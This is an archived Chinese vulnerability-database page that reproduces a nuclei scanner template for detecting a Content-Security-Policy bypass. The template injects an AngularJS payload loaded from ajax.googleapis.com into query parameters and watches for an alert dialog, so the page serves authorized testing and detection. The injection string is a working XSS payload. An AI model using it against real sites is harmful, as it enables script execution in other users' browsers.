---
title: 'google-ajax-csp-bypass: Content-Security-Policy Bypass - Google AJAX'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Ajax CSP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-ajax-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Bks2lY1DcMRbJ7aKVM-_-wmzM7fhzowq2fwRCN3BtpCCPI_VtAQzE3GhHb_6cf5EIQT8zsT9KKNJYdZeOFzoK9Q35ywpujPtjIqbmDTOzuc2K9pZECs
references:
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deteact.com/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
---

# google-ajax-csp-bypass: Content-Security-Policy Bypass - Google AJAX

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bks2lY1DcMRbJ7aKVM-_-wmzM7fhzowq2fwRCN3BtpCCPI_VtAQzE3GhHb_6cf5EIQT8zsT9KKNJYdZeOFzoK9Q35ywpujPtjIqbmDTOzuc2K9pZECs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Ajax CSP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-ajax-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google AJAX
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-ajax,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_ajax_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.3/angular.js"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_ajax_csp_xss == true"
# digest: 4b0a00483046022100a27ec0457142376ebae0ff6697874c5e58cdab2fca21a81cb8d8949016191e44022100d0ff4fc0b2ed7b1a2d207c02906298e3717ab5f5190f26b8d44e45600f906c7c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-ajax-csp-bypass-content-security-policy-bypass-google-ajax.yaml`](../../pocs/2025/2025_google-ajax-csp-bypass-content-security-policy-bypass-google-ajax.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-ajax-csp-bypass.yaml
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deteact.com/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
